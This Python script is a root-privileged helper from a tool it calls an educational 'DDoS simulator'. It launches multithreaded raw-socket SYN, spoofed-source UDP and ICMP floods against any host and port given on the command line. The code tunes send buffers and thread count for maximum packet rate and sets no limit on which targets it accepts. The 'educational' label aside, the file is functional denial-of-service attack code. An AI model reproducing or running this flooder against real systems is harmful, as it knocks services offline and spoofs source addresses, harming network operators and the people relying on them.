"""Privileged raw-socket flood helper for the DDoS simulator.

Runs under ``sudo`` (spawned by ddos_tool when the app is not root) so the
educational SYN / UDP-spoof / ICMP raw-socket engines keep working. It only
sends packets; it never receives anything. Spawns ``threads`` sender threads
each with its own raw socket to maximise packet rate. Prints one status line
per second: ``C <count>``. Terminate with SIGTERM to stop.
"""
import os
import signal
import socket
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from app.tools.ddos_tool import _raw_icmp, _raw_syn, _raw_udp  # noqa: E402

KIND_PROTO = {"syn": socket.IPPROTO_TCP, "udp": socket.IPPROTO_UDP,
              "icmp": socket.IPPROTO_ICMP}

SOCKET_BUFFERS = {"syn": 4 * 1024 * 1024, "udp": 4 * 1024 * 1024,
                  "icmp": 4 * 1024 * 1024}


def _sender(kind, sock, host, port, spoof, sticky, rate, started, counter, stop):
    seq = 0
    while not stop.is_set() and time.time() - started < _DURATION:
        try:
            if kind == "syn":
                _raw_syn(sock, host, port, spoof, seq, src_ip=sticky)
            elif kind == "udp":
                _raw_udp(sock, host, port, spoof, 512, src_ip=sticky)
            else:
                _raw_icmp(sock, host, seq)
            seq += 1
            counter[0] += 1
            if rate:
                el = time.time() - started
                target = rate * el
                if counter[0] > target:
                    time.sleep((counter[0] - target) / rate)
        except Exception:  # noqa
            time.sleep(0.001)


_DURATION = 0


def main():
    global _DURATION
    kind = sys.argv[1]
    host = sys.argv[2]
    port = int(sys.argv[3])
    rate = int(sys.argv[4])
    duration = int(sys.argv[5])
    spoof = sys.argv[6] == "1"
    sticky = sys.argv[7] if len(sys.argv) > 7 and sys.argv[7] != "0" else None
    threads = int(sys.argv[8]) if len(sys.argv) > 8 else 4
    threads = max(1, min(threads, 16))
    _DURATION = duration

    signal.signal(signal.SIGTERM, lambda *a: sys.exit(0))

    started = time.time()
    sent = [0]
    stop = threading.Event()
    senders = []
    for _ in range(threads):
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, KIND_PROTO[kind])
        try:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SOCKET_BUFFERS[kind])
        except Exception:  # noqa
            pass
        t = threading.Thread(target=_sender, args=(kind, sock, host, port, spoof,
                                                   sticky, rate, started, sent, stop),
                             daemon=True)
        t.start()
        senders.append(t)
    last = [0.0]
    while time.time() - started < duration and any(t.is_alive() for t in senders):
        time.sleep(0.2)
        now = time.time()
        if now - last[0] >= 1.0:
            last[0] = now
            print(f"C {sent[0]}", flush=True)
    stop.set()
    print(f"C {sent[0]}", flush=True)


if __name__ == "__main__":
    main()
